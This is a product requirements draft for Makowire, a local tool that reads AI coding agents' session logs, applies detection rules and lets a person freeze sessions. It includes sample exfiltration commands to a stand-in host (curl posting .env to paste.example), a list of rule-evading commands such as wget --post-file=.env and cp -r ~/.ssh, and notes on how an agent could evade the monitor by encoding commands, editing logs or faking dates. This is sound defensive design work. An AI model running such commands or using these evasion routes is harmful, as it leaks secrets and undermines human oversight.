# Makowire: Product Requirements

| | |
|---|---|
| Status | Draft 3, for review. A small command-line app comes first (0.1), then a desktop app (0.2) |
| Date | 23 December 2026 |
| First release | 0.1, a command-line app for one computer. 0.2 adds a desktop app |
| Language | Rust |
| Code so far | Build steps 1 to 4 and 6 to 8, and part of 9 (section 16): the Claude Code and Codex readers, storage with secret removal, the five rules, `scan`, `suspend`, `resume` and `stop` for Claude Code, and `watch`, `report`, `silence`, `purge`, `demo`, `sources`, and the overview that `mako` shows without a command. Two rounds of tuning are done, on one person's logs |

## 1. What it is

**Makowire shows what AI tools and agents are doing, flags what looks wrong, lets you stop it, and lets you prove what happened.**

It is to AI activity what Wireshark and a SIEM are to network and server activity. It does five things:

| | Question it answers |
|---|---|
| **See** | What are my AI tools and agents doing right now, and what did they do earlier? |
| **Detect** | Which of that needs a human to look at it? |
| **Investigate** | What led up to it, and what happened next? |
| **Respond** | Can I freeze this session now, while I work out what it is doing? |
| **Report** | Can I hand someone the evidence? |

It starts as a small command-line app and becomes a desktop app.

### Two promises

1. **Makowire never acts on its own.** Watching changes nothing. It suspends, stops or isolates an agent only when a person chooses to and confirms.
2. **Makowire never pretends to see more than it does.** Where data is missing, the screen says so. A security tool that hides its blind spots is worse than none.

## 2. Why build it

AI tools now run commands, edit files, read secrets and call outside services. The record of that is scattered:

- Each vendor logs differently, and much of it is off or hidden by default. Claude Code, Codex and Gemini CLI all ship with telemetry export turned off [1][2][3].
- Local session logs are detailed but unreadable by hand. The development machine for this project holds **2.5 GB of Claude Code logs in 193 files**, the largest 192 MB.
- They also disappear. Claude Code deletes local transcripts after 30 days by default [4]. OpenAI's compliance log platform keeps 30 days [5].
- A SIEM can store these events, but it doesn't know that "read `.env`, then `curl` to an unknown host" in one AI session is a story worth telling.

### Who else is here

| Product | What it does | What it leaves open |
|---|---|---|
| [agentglass (BjoernSchotte)](https://github.com/BjoernSchotte/agentglass), 26 stars | Terminal UI over local logs of many coding agents. Has rules for cost, errors and stuck agents. **The closest thing to Makowire 0.1.** | Built for developers running agents. Its README describes no case or compliance reporting |
| [agentglass (SirAllap)](https://github.com/SirAllap/agentglass), 351 stars | Desktop app that tracks and steers coding agents, using hooks | Productivity focus, not security |
| [AgentWire](https://github.com/qmmughal/AgentWire), 6 stars | Trace server with regex checks for injection and personal data | Very early; no working UI |
| Elastic, Datadog | Take in Claude telemetry or compliance logs [6][7] | Need a SIEM and someone to write the detections |
| Browser extensions for "shadow AI" | See prompts typed into web chat | A buyer's guide notes they miss terminal agents and local MCP servers [8] |

Star counts were read on 23 December 2026. Large commercial AI security vendors exist too and have not been researched yet (section 15).

**The honest reading:** a nice terminal viewer for agent logs already exists, so a viewer alone is not a reason to build this. Makowire has to win on three things:

1. **Security detections** that connect several steps into one finding.
2. **Evidence**: where each fact came from, how far to trust it, and a report that can be handed over.
3. **One view across vendors.**

## 3. Who it is for

| Stage | Person | What they need |
|---|---|---|
| 0.1 and 0.2 | A developer or security-minded engineer using Claude Code or Codex | "What did it just do on my machine, and should I worry?" |

Makowire is built for one person on one computer.

## 4. What Makowire can and can't see

This table is the most important part of the document.

### Tools and agents

| Source | How | Prompts | Tool calls | Release |
|---|---|---|---|---|
| **Claude Code** | Local session files in `~/.claude/projects/` | Yes | Yes, with inputs and results | **0.1** |
| **Codex** (OpenAI) | Local session files in `~/.codex/sessions/` | Yes | Yes | **0.1** |
| Claude Code, Cowork, Codex | OpenTelemetry sent to Makowire | Off by default in Claude Code and Codex [1][2] | Claude Code hides details by default [1] | 0.3 |
| Agents you build | OpenTelemetry, any framework that supports it | Only if the app turns it on | Tool name always; arguments are opt-in in the standard [9] | 0.3 |
| **Antigravity CLI** (replaced Gemini CLI on 18 June 2026 [3]) | Its hooks. No documented built-in export was found [10] | To be tested | To be tested | 0.3 |
| AgentShield | Its audit log file | No | Yes, with secrets removed | 0.3 |

### Chat apps

Chats with Claude, ChatGPT or Gemini in a browser or phone app are not covered. Makowire has no reader for them. Opening a person's own exported data may come later. The export formats still need checking.

### What nobody can see through these sources

- An AI app used on a personal phone or an unmanaged laptop.
- Local actions that never reached a log. Anthropic says this plainly about its own API [11].
- What the model "really" intended. Makowire records actions, not motives.

**Rule for all docs and marketing:** never say "see everything your AI does". Say "see what your AI tools record, and know what they don't".

## 5. Principles

1. **Useful within a minute.** Install, run `mako scan`, see your own alerts. No account, server, config or agent changes.
2. **Local first.** Makowire makes no network connections in 0.1 or 0.2. No telemetry, no update check. (The part of Windows that draws the desktop app does: section 12.1.)
3. **Read only until a person acts.** Never write to, lock or change another tool's files. Response actions affect running processes, never files.
4. **Say what's missing.** Every source shows its health and gaps.
5. **Few alerts, good alerts.** A rule that cries wolf gets fixed or removed.
6. **Simple words.** "Read a secret, then contacted a new site", not "Anomalous exfiltration vector".
7. **Standalone.** It needs no other product. AgentShield is one optional source among many, and nothing in Makowire depends on it.

## 6. Release 0.1

> Type `mako scan` and learn what your AI coding tools did that looked risky, and why.

0.1 is deliberately small. It proves the hard parts: reading the logs, rules worth trusting, honest evidence, and finding the right process to suspend. Detailed viewing belongs to the desktop app (section 12.1).

### 6.1 In scope

**See**
- Finds Claude Code and Codex sessions by itself.
- Lists running sessions, and follows them live.

**Detect**
- Five built-in rules (section 8), run on live and past events.

**Investigate**
- Every alert prints the exact events that caused it, with source file and line.
- A report shows what happened before and after, in order.

**Respond**
- Suspend, resume or stop one running session on this machine (section 6.7).

**Report**
- One session or one alert, as Markdown (for people) or JSON (for machines).
- States what was seen, what was missing, and whether each fact can still be checked against the original log (section 7.1).

**Sources**
- For each source: found or not, last event, records read, records not understood, and known gaps.

### 6.2 Not in 0.1

Any full-screen or graphical interface, search and filtering beyond `--project`, web UI, accounts, servers, OpenTelemetry, Gemini, custom rules, email or Slack alerts, AI-written summaries, network isolation, automatic responses, approving or blocking individual tool calls.

### 6.3 Commands

```text
mako                        running sessions, recent alerts, source health
mako scan                   run the rules on the last 7 days, print alerts, exit
mako watch                  follow running sessions, print alerts as they happen
mako report <id>            print a report for a session or alert
mako sources                show what Makowire can and can't see here
mako suspend <id>           freeze a running session
mako resume <id>            let it continue
mako stop <id>              end it
mako silence [id]           stop showing this alert's cause in this project, or list what is silenced
mako purge                  erase everything Makowire has stored
mako demo                   run scan on built-in sample data
```

Options: `--undo` for `silence`, `--since 24h|30d|all` and `--project <name>` for `scan`, `--events` for `watch` to print every event and not only alerts, and `--json` for `scan`, `sources` and `report`. Reports print to the terminal. `mako report <id> --out report.md` saves one, and never replaces a file. Use it instead of `>`, because Windows PowerShell can garble letters outside English that way.

**Makowire has no background service.** It reads logs only while a command is running, and catches up from the log files the next time. A log deleted between two runs is never seen, and `sources` says so.

`scan` looks at events from the last 7 days unless `--since` says otherwise, going by event time and not file date. It always prints the exact range it checked. Exit codes, so scripts can use it:

| Code | Meaning |
|---|---|
| 0 | Every source could be read, and there were no alerts, or only silenced ones |
| 1 | At least one alert in range that isn't silenced, even if an earlier scan already reported it |
| 2 | The scan failed or a source couldn't be read. This wins over 1, and any alerts found are still printed |

Records that weren't understood don't change the exit code, but their count is always printed. `mako` without a command and `sources` give 2 when a source couldn't be read, and never 1.

`demo` lets anyone try the app, and take screenshots, without exposing real sessions. It writes made-up logs to a temporary folder, reads them the normal way, and deletes them again.

`silence` and `purge` ask for confirmation and only work in a terminal, like `suspend`. An agent must not be able to hide its own alerts. `purge` refuses while a session is suspended or another Makowire is running. It overwrites the data before deleting it, and never touches the logs of the AI tools.

### 6.4 What it prints

```text
$ mako scan
Checked 16 Dec 14:05 to 23 Dec 14:05. Claude Code: 31 sessions. Codex: 2.

[!!] HIGH  Read a secret, then contacted an outside site            alert 7f3a
     shop-api, Claude Code, session a1b2 (still running)
     14:02:24  read   .env
     14:02:31  shell  curl -d @out.txt https://paste.example
     Not proven: Makowire can't tell whether the secret was in the request.
     Next: mako report 7f3a   or   mako suspend a1b2

1 alert. 12 records not understood (see: mako sources).
```

Rules for the output:

- Readable at 80 columns, over SSH, and when piped to a file.
- Severity always has a symbol and a word, never colour alone. `NO_COLOR` is respected.
- Every alert says what it does **not** prove, and names the next command.

### 6.5 Done means

| # | Test | Status on 24 December 2026 |
|---|---|---|
| 1 | On a machine with real logs, `scan` shows progress within 2 seconds. A second scan with nothing new finishes within 2 seconds | Met: 1.2 to 1.6 s until progress, 0.7 s for the second scan |
| 2 | `watch` prints an alert within 2 seconds of the action being written to the log | Tested, with 4 s allowed on a busy computer |
| 3 | A 200 MB session file is read with under 150 MB of memory | Met: 15 MB, on a made-up 190 MB file |
| 4 | Each of the five rules fires on its attack sample and stays quiet on its safe sample | Tested |
| 5 | An unknown or broken record is counted and shown by `sources`. It never crashes the app or vanishes silently | Tested |
| 6 | Text containing terminal control codes can't change the screen, title or clipboard | Tested |
| 7 | Killing the app at any moment loses no stored alert and doesn't double-count on restart | Tested |
| 8 | No file belonging to another tool changes, and no network connection is made, both checked by a test | Tested |
| 9 | Known secret formats never appear in the database or in a report | Tested |
| 10 | Runs on Windows, Linux and macOS in CI | Met: the first run on GitHub passed on all three, 24 December 2026 |
| 11 | Suspend freezes a test session and the processes it started, and resume continues it, on all three systems | **Open** on macOS. Tested on Windows, partly on Linux |
| 12 | If the session can't be matched to one process with certainty, the action is refused with a reason. A reused process ID is never touched | Tested |
| 13 | No alert, log text or rule can trigger an action. `suspend` and `stop` need a typed confirmation in an interactive terminal, and refuse to run without one | Tested |
| 14 | A suspended session is shown by every later `mako` run until it is resumed or stopped, even after a crash | Tested |
| 15 | Changing folder during a session doesn't change what counts as outside the project | Tested |
| 16 | A session with no recorded permission mode shows as unknown, never as safe | Tested |
| 17 | A report correctly shows Verified, Changed and Original gone when the source file is intact, edited and deleted | Tested |
| 18 | `scan` checks exactly the range it prints, and returns the right code for no alerts, alerts and an unreadable source | Tested |

The numbers in the tests are targets. The status column has the measurements, taken on one Windows laptop. Timing and memory were measured by hand and are not part of the automatic tests.

### 6.6 Real-world log facts the build must handle

Found by looking at the structure of real logs on the development machine:

- **Volume.** 2.5 GB is normal for a heavy user. By default load the last 7 days, and offer the rest. Read line by line and remember the position in each file.
- **Most lines aren't actions.** Claude Code files mix `assistant` and `user` records with many internal kinds (`api-request-blob`, `atis-latch`, `custom-title` and more). Tool calls and results sit inside the message content.
- **Some actions are recorded twice.** `api-request-blob` records repeat tool calls that also have a normal record. Count only the normal one.
- **Some prompts hide elsewhere.** A prompt sent while Claude is busy is stored only as a `queued_command` attachment, never as a `user` record.
- **"User" doesn't mean a person.** Reminders, summaries, background task results and messages from other agents are also `user` records.
- **Sub-agent files carry no permission mode.** Their events are stored as unknown. MW-004 has to look at the parent session and say that it did.
- **History is copied.** In a sample of 60 files, about 1 record ID in 7 appeared more than once.
- **Codex compresses its sessions.** Both session files found were `.jsonl.zst`. A reader that looks only for `.jsonl` finds nothing. Makowire reads both. It has not been seen whether a session is plain text while it is still running. If it is, compressing it later repeats no events, because their IDs don't depend on the file.
- **Codex runs its tools from code.** In both files, every tool call was JavaScript given to one tool, `exec`. The real commands are inside that code. Codex kept its own tidy record for only 27 of 283 commands, so Makowire reads the code itself. It never runs it. If the code hides or builds a command in a way Makowire can't follow, the whole code is kept and marked as an unknown command. The rules can't check those.
- **Codex rarely says whether a command worked.** "Script completed" only means the code ran. The outcome is then stored as not recorded, never as a success.
- **Formats change without notice.** Treat both as unstable. Read only the needed fields, record the tool version, and keep a small sample file per version as a test.
- **Files get deleted.** Alerts and the events behind them must survive the original log's removal.

### 6.7 Response actions

A SOC analyst who sees something unusual contains it first and investigates second. Makowire works the same way.

| Action | What it does | Can it be undone? | Release |
|---|---|---|---|
| **Suspend** | Freezes the session's process and everything it started. Nothing is lost from memory, so it can be examined | Yes, with Resume | **0.1** |
| **Resume** | Lets a suspended session continue | Yes, suspend again | **0.1** |
| **Stop** | Ends the session's processes. Unsaved work may be lost | No | **0.1** |
| **Isolate** | Cuts the session's network access but leaves it running | Yes | 0.3, if the test below passes |

**Suspend is the default choice**, because it is quick and can be undone. A frozen session also sends nothing new, so it covers much of what isolation is for until 0.3.

**How it works**

1. Run `mako suspend <id>` with the session ID from an alert or from `mako`. The desktop app adds a button for it.
2. Makowire shows the project, process ID, child processes and what may be lost.
3. The person types the project name to confirm, and can add a reason. `resume` needs no confirmation.
4. Makowire checks the process ID and start time again, acts, checks the result, and shows whether it worked.

**Rules**

- A person decides every time. Logs can be faked, so an automatic response would let an attacker freeze someone's work by writing the right text.
- Every action is recorded: time, action, session, alert, processes, reason and result, including failures. Reports include it.
- There is no `--yes` option. An AI agent that can run commands could otherwise use Makowire to stop other sessions. This raises the bar but is not a wall: a program on the same user account can fake a terminal, or end the process directly.
- Never ask for administrator rights in 0.1. If the system refuses, say so.
- Suspended sessions stay clearly marked until resumed or stopped.

**Finding the right process.** On the development machine, Claude Code keeps a small file per running session in `~/.claude/sessions/`, holding the session ID, process ID and process start time. This isn't a documented format, so treat it as unstable. On Windows the start time is exact, and Makowire requires it to be equal. On Linux and macOS it checks that the process started before the session noted its own start, which rules out a reused ID. If anything is missing or doesn't fit, it refuses. Codex keeps no such link that has been found, so its actions show as unavailable.

**How it acts.** Parents are frozen first, and Makowire keeps looking until no new child appears. The list of processes is saved before any of them is touched, so a crash can't leave a frozen one unrecorded. `stop` freezes everything first and then ends it, so nothing can start a replacement. Afterwards it checks the real state and names every process it didn't work on. It refuses to run from inside the session it would freeze.

**What it can't do**

- Undo anything. Data already sent is gone, and deleted files stay deleted.
- Reach work running elsewhere, such as cloud sessions or a remote server.
- Guarantee that every process is caught. One that detached itself from the session may keep running.
- Promise a clean resume. A long pause may drop the connection to the AI service. **To be tested.**

**Test before promising Isolate.** Ordinary firewall rules apply to a program, not a session. Blocking `claude` could cut off every Claude session, yet miss a `curl` that the session started. It will probably need administrator rights too. If it can't be limited to one session, the screen must say what else it affects, or the feature is dropped.

## 7. The event format

Every source is turned into one shape. The command line, rules, reports, desktop app and later the web UI depend only on this, so adding a source never means changing a rule.

```json
{
  "v": 1,
  "id": "9f2c…",
  "time": "2026-12-23T14:02:31.120Z",
  "source": { "kind": "claude_code", "version": "x.y.z", "file": "…/a1b2.jsonl", "line": 412 },
  "trust": "local_log",
  "session": "a1b2…",
  "agent": "main",
  "project": { "name": "shop-api", "root": "/home/sam/shop-api" },
  "cwd": "/home/sam/shop-api/deploy",
  "permission": { "level": "off", "raw": "bypassPermissions" },
  "kind": "tool_call",
  "tool": { "name": "Bash", "class": "shell", "server": null, "shell": "posix", "call_id": "toolu_…" },
  "target": { "type": "host", "value": "paste.example" },
  "text": "curl -d @out.txt https://paste.example",
  "outcome": null,
  "missing": [],
  "redacted": 0,
  "raw_hash": "sha256:…"
}
```

| Field | Rule |
|---|---|
| `id` | Built from the source and its own record ID, so reading a file twice never creates duplicates. The same ID with different content is flagged, because it could be an attempt to hide an action |
| `agent` | `main`, or the sub-agent's ID |
| `kind` | One of `prompt`, `response`, `context`, `tool_call`, `tool_result`, `session`, `error` (`approval` and `config` when a rule needs them). `context` is text added by a tool or another agent, not typed by a person |
| `text` | The prompt, response, command, tool arguments or result |
| `target` | The file or host acted on. For a shell command it is only the first web address, for display. Rules must read the whole command |
| `outcome` | `ok`, `error` or `denied`, on results only |
| `tool.class` | One of `shell`, `read`, `write`, `web`, `mcp`, `agent`, `other`. Rules use the class, not each vendor's tool name |
| `tool.shell` | `posix` or `powershell`, for shell commands only. The same text can mean different things in each |
| `project.root` | The Git root of the session's **first** working folder, or that folder if there is no Git root. It stays fixed for the whole session. If it would be the home folder or a whole drive, it is `null` |
| `cwd` | The working folder at that moment. Used to resolve relative paths before comparing them with `project.root` |
| `permission.level` | `ask` (a person approves), `auto` (approved by the tool or limited by a sandbox), `off` (no checks), or `null` if not recorded. `raw` keeps the vendor's own value |
| `raw_hash` | Hash of the original line, taken before redaction |
| `missing` | Names what the source didn't provide, such as `["text"]`. Empty is not the same as hidden |
| `trust` | How far to believe the record (below) |

**What real logs provide.** Checked on the development machine: 40 recent Claude Code files (up to 5,000 lines each) and both Codex files.

- **Folder.** Every Claude Code file records `cwd`, but it changed during the session in 12 of 40. That is why `project.root` is fixed at the start: otherwise an agent could move "outside" to "inside" with one `cd`. Codex records it too.
- **Permission mode.** Claude Code writes `permissionMode` on some user records, never on tool calls. Carry the last value forward. 9 of 40 files had none, so those sessions are `null` and listed as missing, never assumed safe. Codex records `approval_policy` and `sandbox_policy` for each turn.

**Trust levels**

| Level | Meaning | Example |
|---|---|---|
| `local_log` | Written on the user's machine. The user, or the agent itself, could have edited it | Claude Code session file |
| `reported` | Sent by the app over the network | OpenTelemetry |
| `vendor` | Recorded by the vendor on its own servers | An AI company's own log |
| `signed` | Has a signature Makowire checked | AgentShield log with a trusted key |

Reports print the trust level next to the facts. A log an agent can edit is useful, but it isn't proof.

OpenTelemetry's AI conventions are an input format, not Makowire's own. They are still marked "Development" and had their first separate release (v0.1.0) in November 2026 [9].

### 7.1 Evidence after the original is gone

Claude Code deletes transcripts after 30 days by default [4], but alerts are kept longer. Makowire keeps its own redacted copy of an alert's events, with the hash of each original line. When a report is written, it looks for each original again and prints one of these:

| Status | Meaning |
|---|---|
| **Verified** | The original line is still there and matches its hash |
| **Changed** | The file is there, but the line no longer matches or is missing. Shown as a warning |
| **Original gone** | The file no longer exists. The report rests on Makowire's copy alone |
| **Could not be checked** | The file is there but can't be read |

- With "Original gone", the hash proves something only if someone else kept the original file. The report says so in plain words.
- Makowire never copies raw logs by itself, because they can hold secrets. For a serious incident, the report tells the person which original files to preserve, and when they are likely to be deleted.
- Makowire's copy is not tamper-proof. Someone with the same user account could edit it.

## 8. Detection rules

### 0.1 rules

| ID | Alert | Fires when | Severity | Likely false alarm |
|---|---|---|---|---|
| MW-001 | Read a secret, then contacted an outside site | Same session: a secret file is read, then within 50 events or 10 minutes a command or web tool contacts a host that isn't local or silenced | High if data is sent, otherwise Medium | Loading `.env` to call your own API |
| MW-002 | Ran a destructive or blind command | Shell command deletes a folder, or everything in one, outside `project.root`, wipes a disk, force-pushes, deletes the main branch on the server, ends Makowire or deletes its database, or pipes a download into a shell | Medium for a folder. High for the rest, and for deleting the whole project, home folder or drive | Official installers |
| MW-003 | Changed its own rules | A write to agent settings, hooks, MCP config or instruction files (`CLAUDE.md`, `AGENTS.md`) | Medium. A project's own instruction files share one entry | The user asked for it |
| MW-004 | Worked without approval prompts | A tool call ran while `permission.level` was `off`. One alert per session | Medium | Deliberate use in a sandbox |
| MW-005 | Touched credentials outside the project | Reads SSH keys, cloud credentials, browser data or another tool's login file, outside `project.root`, or has a tool print its login | High | Deployment work |

- If `project.root` is `null`, "outside the project" can't be judged. MW-005 then fires on any known credential location. MW-002 fires on recursive deletes, and the alert says the project is unknown.
- If `permission.level` is `null`, MW-004 stays quiet and `sources` counts the session as "permission mode unknown".
- A command the person refused raises no alert, because it never ran.
- Temporary folders never count as "outside the project".
- **Deliberate gaps:** deleting one named file outside the project raises nothing, web searches don't count as contacting a site, and MCP tools aren't checked for contact yet.
- **False dates:** `scan` goes by the date in the log, so a log with false old dates can keep an alert out of the 7-day view. `--since all` shows it.
- Three kinds are usually normal, so lists give each of them one entry for all sessions: MW-004, a project's own instruction files (MW-003), and contact without sending data (MW-001). One that comes back after being silenced gets its own entry again.
- One alert per cause and session. Repeats raise a counter instead of adding rows. Two rules group more: MW-001 has one alert for all sites that were only contacted, and MW-002 one for all deleted folders.
- `mako silence` marks what caused an alert as normal in one project: a site, a file, a deleted folder or an exact command. Anything else still raises an alert, and a new cause brings a silenced alert back and is named. For MW-004 it covers the whole project. `scan` always prints how many alerts were silenced.
- **Known limit:** these rules read the text of commands. One that is encoded, or hidden in a script file, gets past them. Inline scripts (`python -c`, `node -e`) are read as code since 25 December 2026: a file counts if the script opens, writes, copies or deletes it, also through a variable, a list or a function. Not followed: commands that such a script starts itself (`os.system`, `subprocess`). The docs must say so.

### Rule quality

Every rule ships with an attack sample, a safe sample, a plain explanation, what it doesn't prove, and what to do next, including whether suspending is sensible. Before 0.1, run all rules over real local logs, label each alert by hand, and publish the counts. **If fewer than half of a rule's alerts were worth looking at, change it or drop it.**

**First tuning round, 23 December 2026.** One person's logs, 48,000 events, alerts labelled by the builder and not yet by their owner.

| Rule | Alerts | What was found | Change |
|---|---|---|---|
| MW-001 | 2 | Both were ordinary lookups after reading `.env.local`, with no data sent | Split into High (data sent) and Medium |
| MW-002 | 8, then 3 | 1 or 2 of 8 were worth opening. Most were an agent deleting single files it had made | Only whole folders count |
| MW-003 | 8 | All accurate. About half were edits to `CLAUDE.md` | None yet |
| MW-004 | 51 | One habit, repeated per session | Shown as one entry |
| MW-005 | 1 | A read of `.npmrc` in the home folder | None |

**Second round, 24 December 2026.** The same person's logs, 68 alerts. The builder proposed the labels and the owner agreed with them.

| Rule | Alerts | Worth seeing | Change |
|---|---|---|---|
| MW-001, no data sent | 3 | 0 | One shared entry |
| MW-002, folder deleted | 2 | 0 | High to Medium |
| MW-002, the rest | 1 | 1 | None |
| MW-003, own instructions | 3 | 0 | One shared entry |
| MW-003, the rest | 5 | 5 | None |
| MW-004 | 53 | One habit | Already one entry |
| MW-005 | 1 | 1 | None |

**Attack round, 24 December 2026.** The builder attacked Makowire with made-up logs. Nobody independent has done this yet.

| Attack | Before | After |
|---|---|---|
| 52 kinds of made-up secrets in commands | 10 removed | 50 removed. A name disguised with invisible or look-alike characters still gets through |
| A known kind of secret in each of 451 places in a log, in two ways | None stored or shown | Same |
| A dangerous command dated 1970 | Missing from the normal scan | Shown |
| One folder that can't be opened | No Claude Code log was read | Reported, and all others are read |
| A faked session that names another program | Shown like any other | Warning before the confirmation |
| 66 libraries, against the OSV list of known vulnerabilities | None listed | Same |

That leaves 9 separate alerts, 7 of them worth seeing, and 3 shared entries. Deleted folders stay below the bar of one in two, on only two alerts. They were kept because a wrongly deleted folder is serious. MW-001 with data sent has never fired on real logs, so nothing is known about its false alarms.

**Third round, December 24: sneaky commands.** Of 58 commands an agent could use to get around the rules, 34 were caught at first and 55 are now, such as `cat .e*`, `find ~ -delete`, `cp -r ~/.ssh` and `wget --post-file=.env`. On real logs this added one alert outside the test session, and it was accurate. Three are left out on purpose, because they are nearly always normal: `npx package`, packing the whole project folder and sending it, and pushing with git.

### Later rules

First use of a new tool or MCP server (0.3), runaway loops and cost spikes (0.3), instructions hidden in a web page or file followed by a sensitive action (0.4).

### Mapping to known frameworks

| Rule | OWASP Agentic Top 10 [12] | MITRE ATLAS [13] |
|---|---|---|
| MW-001 | ASI02 Tool Misuse and Exploitation | AML.T0086 Exfiltration via AI Agent Tool Invocation |
| MW-002 | ASI05 Unexpected Code Execution | To map |
| MW-003 | ASI06 Memory and Context Poisoning | AML.T0081 Modify AI Agent Configuration |
| MW-004 | ASI03 Identity and Privilege Abuse | To map |
| MW-005 | ASI03 Identity and Privilege Abuse | To map |

This mapping is a first proposal. Names came from secondary sources, so check them against the official lists before publishing.

## 9. How it is built

### Why Rust

One small file to install, no runtime, steady memory on huge logs, safe parsing of untrusted text, and the same core for the command line and the desktop app. The cost is slower early progress and a learning curve. That is acceptable because log parsing at this size is the heart of the product.

### Shape

```text
 session files ──► reader ──► normaliser ──┬──► rules ──► alerts ──┐
                  (follows)   (one format)  │                       ▼
                                            └──────────────────► redaction ──► SQLite ──► CLI, desktop app, reports
```

- **One crate with modules** (`sources`, `event`, `redact`, `store`, `rules`, `respond`, `report`, `demo`, `cli`). Everything except `cli` goes in the library part, so the desktop app can use it unchanged. Split it into separate crates when 0.2 starts.
- A `Source` interface is justified from day one, because 0.1 already has two sources.
- Rules are plain Rust functions in 0.1. A rule file format comes in 0.4, once real rules show what it needs.

| Need | Choice |
|---|---|
| Terminal output | Plain printed lines. No screen library |
| Desktop app (0.2) | Tauri: the Rust core with web screens. |
| Storage and search | SQLite through `rusqlite`, with its built-in full-text search from 0.2 |
| Following files | `notify`, with periodic checks as a fallback |
| Parsing | `serde_json`, line by line; `zstd` for Codex |
| Commands | `clap` |
| Finding processes | `sysinfo` |
| Suspend and resume | Stop and continue signals on Linux and macOS, through `ps` and `kill`. On Windows, `NtSuspendProcess`: undocumented, but unchanged for decades. Tested on Windows, and on Linux processes through WSL. Not yet on macOS |

Check each crate's current version and licence when adding it. A ready-made download has to include the licence notices of the libraries in it.

### Storage

- One SQLite file in the user's app data folder, readable only by that user.
- **Rules must see the text before redaction.** Otherwise `PASSWORD=$(curl ...)` could hide a command from them. So rules run while a log is being read, and only redacted text is stored with the alert.
- Each file's events and reading position are saved in one transaction, so a crash can't lose or repeat events.
- `MAKOWIRE_DIR` moves the folder, for tests and for people who want it elsewhere.
- Stores normalised, redacted events. Large outputs are cut to 16 KB with a pointer to the original file.
- Default retention is 90 days for events, counted from when Makowire stored them. Going by the date in the log would let a log delete its own events with a false date. Alerts, their events and the record of response actions stay until deleted. `mako purge` erases everything.

SQLite is right for one machine.

## 10. Security and privacy

Makowire gathers sensitive text into one place. That makes it a target.

| Threat | Response |
|---|---|
| Log text attacks the terminal, for example with escape codes that rewrite the screen | Strip all control characters before display. Tested |
| Log text runs as code inside the desktop app, which can suspend sessions | Always insert log text as plain text, never HTML. Strict content policy, no remote content, and only the few core commands the screens need. Tested with hostile samples |
| Log text attacks a report or spreadsheet | Escape Markdown and HTML. If CSV is added, block formulas |
| Crafted file exhausts memory (huge line, zip bomb) | Limits on line length, nesting and decompressed size |
| Database is stolen | Redact before storing, restrict file access |
| The agent edits or deletes its own log | Keep hashes and positions. Flag files that shrink or change behind the reader. State the trust level |
| An agent reads Makowire's own database | MW-005 covers Makowire's folder. It can't be prevented on the same user account, and the docs say so |
| A malicious source fools the rules | Alerts are leads for a human, never automatic verdicts |
| Someone uses Makowire to disrupt work | Actions need a person and a confirmation, work only on the user's own processes in 0.1 and 0.2, and are recorded |
| A suspended agent is resumed or replaced by another program | Can't be prevented on the same user account. Show the session's real state, not the last action taken |

**Redaction limits.** Pattern matching catches known key formats and obvious `password=` text. It won't catch every secret or personal detail. Never claim that it does.

### Watching people

Makowire is for looking at your own AI tools on your own computer. It isn't built for watching other people.

**No productivity scores or rankings of people. Ever.**

## 11. Compliance

**Makowire provides evidence. It doesn't make anyone compliant**, and no screen or document may suggest that it does.

## 12. Roadmap

Each release has one goal and must be useful alone. The order matters more than dates.

| Release | Goal | Main additions | Start only when |
|---|---|---|---|
| **0.1** | Understand AI on my machine, and freeze it if needed | This document, section 6 | Now |
| **0.2** | See and investigate in a real app | Desktop app (section 12.1), search and filters, desktop alerts | 0.1 passes section 6.5, and at least half of its alerts are worth opening |
| **0.3** | Watch every kind of agent | OpenTelemetry receiver, Antigravity, AgentShield logs, new-tool and runaway-loop rules, Isolate if its test passes | The use target in section 13 is met |
| **0.4** | Work like an analyst | Custom rules, saved searches | Users ask for rules they can't write |

**Automatic responses are left out on purpose.** Promise 1 says a person always decides. Reconsider only if people ask for it and measured false alarms are low enough to justify it.

### 12.1 Release 0.2: the desktop app

> Open Makowire, see what every session is doing, and follow an alert from start to finish without typing a command.

```text
 ◢ Makowire   [Alerts ◢ 3]  Sessions  What it can see        1 session running
                          ◢◣                     ◢
 ═══════════════════════════════════════════════════════════════ the wire ═════
     ▬        ▬           ▬          ▬           ▬        ▬
 High                 │ Read a secret, then sent data to an outside site
 ◢ Read a secret, …   │ High in shop-api, Claude Code, today 14:02
   shop-api, 14:02    │ [Suspend session] [End session] [Report] [Treat as normal]
 Medium               │ What happened
 ◢ Deleted a folder … │ ●  14:02:19  Read  src/deploy.ts
   website, 11:20     │ ●  14:02:24  Read  .env
 Often normal         │ ◢  14:02:31  Bash  curl -d @.env paste.example
 ◢ Worked without …   │ What this doesn't prove      What to do next
```

A mako is dark above and pale below, and so is the window. The line in between is the wire: every event hangs below it, in time order, and every alert stands on it as a fin. The bigger the fin, the more serious the alert. Red and amber mean an alert, and nothing else.

| Screen | What it adds over the command line |
|---|---|
| **Alerts** | The cause highlighted, with what came before and after, and the buttons to suspend, resume or end the session |
| **Sessions** | One session or all of them at once: prompts, tool calls and results, with search, filters by kind (later also by tool, project and severity), and details on click |
| **What it can see** | Health and gaps for each source |
| **Report** | Preview, then save as Markdown or JSON |

- **One core, one database.** The app and the command line share the same rules, storage and silenced alerts. They must never disagree about an alert.
- **The command line stays.** Scripts and SSH need it.
- Actions follow section 6.7 exactly, with a confirmation window in place of typing in a terminal.
- Everything works from the keyboard and with a screen reader. Light and dark themes.
- Closing the window stops the watching. Running in the background is a separate choice, off by default.

**Done means**

| # | Test |
|---|---|
| 1 | The app and `mako scan` show the same alerts for the same data |
| 2 | Scrolling and filtering stay smooth with 100,000 events |
| 3 | Hostile log text shows as plain text and can't run code or trigger an action |
| 4 | Suspend, Resume and Stop pass the same tests as in 0.1 |
| 5 | An installer works on Windows, Linux and macOS |
| 6 | Makowire itself makes no network connection |

**So far (24 December 2026, Windows, and Arch Linux in WSL).** The first version of the app is in `app/`. It shows alerts with what came before and after them, each session's timeline with search and filters, and the sources. It can suspend, resume and end a session, note a reason for that, mark an alert as normal and undo that, show and save a report, and notify about new alerts. The reason comes after the action, so that nobody has to type first in an emergency, and can't be changed later. There is an installer for Windows. There are packages for Debian, Ubuntu and Arch Linux. For macOS there are steps that make one disk image for both kinds of Mac. The release workflow builds all of these, installs each one and checks that the app stays open for 20 seconds. This worked on all three systems for 0.2.0-beta.3 (25 December 2026), and on Windows it also removed the app again without leaving its folder. Left: people who try it on a real Mac and on Ubuntu.

| Test above | Result |
|---|---|
| 1 | Same alerts as `mako scan` on real logs: 8 of 8 for 7 days, 68 of 68 in all |
| 2 | 100,000 events: opens in 0.5 s, half the steps while scrolling take under 18 ms, 95% under 22 ms, search takes 0.4 s |
